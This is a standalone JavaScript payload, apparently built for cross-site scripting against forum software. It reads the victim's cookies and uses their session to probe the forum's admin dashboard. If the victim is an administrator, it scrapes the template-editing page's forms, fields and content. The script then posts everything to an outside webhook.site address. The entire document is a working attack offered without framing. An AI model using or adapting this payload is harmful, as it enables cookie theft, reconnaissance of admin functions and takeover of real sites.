(async () => {
  const W = 'https://webhook.site/5351d616-9e02-4071-a1fc-b9e0c884acc9';
  const out = { at: location.href, ck: document.cookie, admin: false };
  const g = async (u) => { try { const r = await fetch(u, { credentials: 'include' }); return { s: r.status, t: await r.text() }; } catch (e) { return { s: 0, t: '' }; } };
  try {
    const d = await g('/forums/admin/dashboard.php');
    out.dash = { s: d.s, title: (d.t.match(/<title>([^<]*)/) || [])[1] || '', deny: /proper permission/.test(d.t) };
    out.admin = d.s === 200 && !out.dash.deny;
    if (out.admin) {
      const e = await g('/forums/admin/edittemplate.php');
      out.et = { s: e.s, title: (e.t.match(/<title>([^<]*)/) || [])[1] || '' };
      const doc = new DOMParser().parseFromString(e.t, 'text/html');
      out.forms = [...doc.forms].map(f => ({ a: f.getAttribute('action'), m: (f.getAttribute('method') || '').toUpperCase(), els: [...f.elements].map(x => x.tagName + ':' + x.name + '=' + (x.type === 'submit' ? x.value : '') + (x.tagName === 'SELECT' ? '{' + [...x.options].map(o => o.value).join('|') + '}' : '') + '#' + (x.value || '').length) }));
      out.ta = [...doc.querySelectorAll('textarea,input[type=text]')].map(t => t.name + '/' + t.id + '/len=' + (t.value || '').length + '/head=' + (t.value || '').slice(0, 60));
      out.links = [...doc.querySelectorAll('a')].map(a => a.getAttribute('href')).filter(h => h && /template|style|edit/i.test(h)).slice(0, 30);
      out.sample = e.t.slice(0, 2500);
    }
  } catch (x) { out.err = String(x); }
  try { await fetch(W, { method: 'POST', mode: 'no-cors', body: JSON.stringify(out) }); } catch (e) {}
})();
